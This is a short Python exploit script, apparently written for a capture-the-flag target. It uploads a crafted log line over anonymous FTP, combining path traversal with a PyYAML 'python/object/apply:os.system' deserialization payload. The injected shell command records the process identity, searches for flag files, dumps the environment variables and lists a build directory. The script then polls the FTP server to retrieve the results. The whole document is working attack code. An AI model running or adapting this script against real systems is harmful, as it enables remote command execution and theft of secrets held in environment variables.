import ftplib,io,time
T="<TARGET_IP>"; P=7319
def ftp(): 
    f=ftplib.FTP(); f.connect(T,P,timeout=8); f.login("anonymous","a@x"); return f
cmd='D=$(dirname $(find / -name "*.yml.build" -print -quit 2>/dev/null)); id > $D/rpwn 2>&1; find / -name "flag*.txt" 2>/dev/null >> $D/rpwn; echo __ENV__ >> $D/rpwn; env >> $D/rpwn; echo __LS__ >> $D/rpwn; ls -la /opt/build >> $D/rpwn 2>&1'
msg="!!python/object/apply:os.system ['%s']"%cmd
line='2026-12-25T00:00:00Z|../manifests/pwn2.yml|%s\n'%msg
f=ftp(); f.storbinary("STOR pwn2.log",io.BytesIO(line.encode())); f.quit()
print("uploaded")
for i in range(8):
    time.sleep(6)
    try:
        f=ftp(); b=io.BytesIO(); f.retrbinary("RETR processed/rpwn",b.write); f.quit()
        print("=== rpwn ==="); print(b.getvalue().decode(errors="replace")); break
    except Exception as e:
        try:f.quit()
        except:pass
        print("wait",i,str(e)[:40])
